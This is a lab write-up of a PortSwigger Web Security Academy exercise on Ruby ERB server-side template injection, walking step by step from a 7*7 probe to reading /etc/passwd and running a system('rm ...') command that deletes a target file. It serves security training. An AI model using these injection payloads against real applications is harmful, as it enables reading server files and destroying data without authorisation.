---
title: "Basic Ruby Server-Side Template Injection | PortSwigger"
description: >-
  Basic Ruby Server-Side Template Injection notes for PortSwigger Web Security Academy labs, including exploitation workflow, payload testing, Burp Suite validation, and remediation context.
icon: brackets-curly
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# Basic Ruby Server-Side Template Injection

### Basic Server-side Template Injection

{% embed URL="https://portswigger.net/web-security/server-side-template-injection/exploiting/lab-server-side-template-injection-basic" %}

The application uses ERB templates unsecured, making it vulnerable to a **Server-Side Template Injection (SSTI)**./
The objective is to execute arbitrary code for **delete file** `morale.txt` located in Carlos' home:/
`/home/carlos/morale.txt`.

{% embed URL="https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Server%20Side%20Template%20Injection/Ruby.md" %}

#### 1. Identification of the Vulnerable Parameter

We find a `message` parameter in the application that **reflects our input** directly in the page. /
This field will be used to inject ERB code.

<figure><img src="../../.gitbook/assets/image (282).png" alt=""><figcaption></figcaption></figure>

#### 2. Check Code Execution (test with 7/*7)

A simple Ruby expression is injected to confirm the SSTI:

```ruby
<%= 7*7 %>
```

If vulnerability is present, the output will display:

<figure><img src="../../.gitbook/assets/image (283).png" alt="" width="563"><figcaption></figcaption></figure>

This proves that Ruby expression is evaluated in the server-side template.

#### 3. Read a Sensitive File: `/etc/passwd`

Once the execution is confirmed, try to read a system file to validate access to the file system:

```ruby
<%= File.open('/etc/passwd').read %>
```

<figure><img src="../../.gitbook/assets/image (284).png" alt=""><figcaption></figcaption></figure>

The content of `/etc/passwd` is then returned in the answer, confirming that you can read files on the server.

#### 4. Delete Carlos `morale.txt` File

To finalize the lab, run a system command to delete the requested file:

```ruby
<%= system('rm /home/carlos/morale.txt') %>
```

This injection starts the `rm` server-side command and removes the `morale.txt` file in the `/home/carlos/` directory.
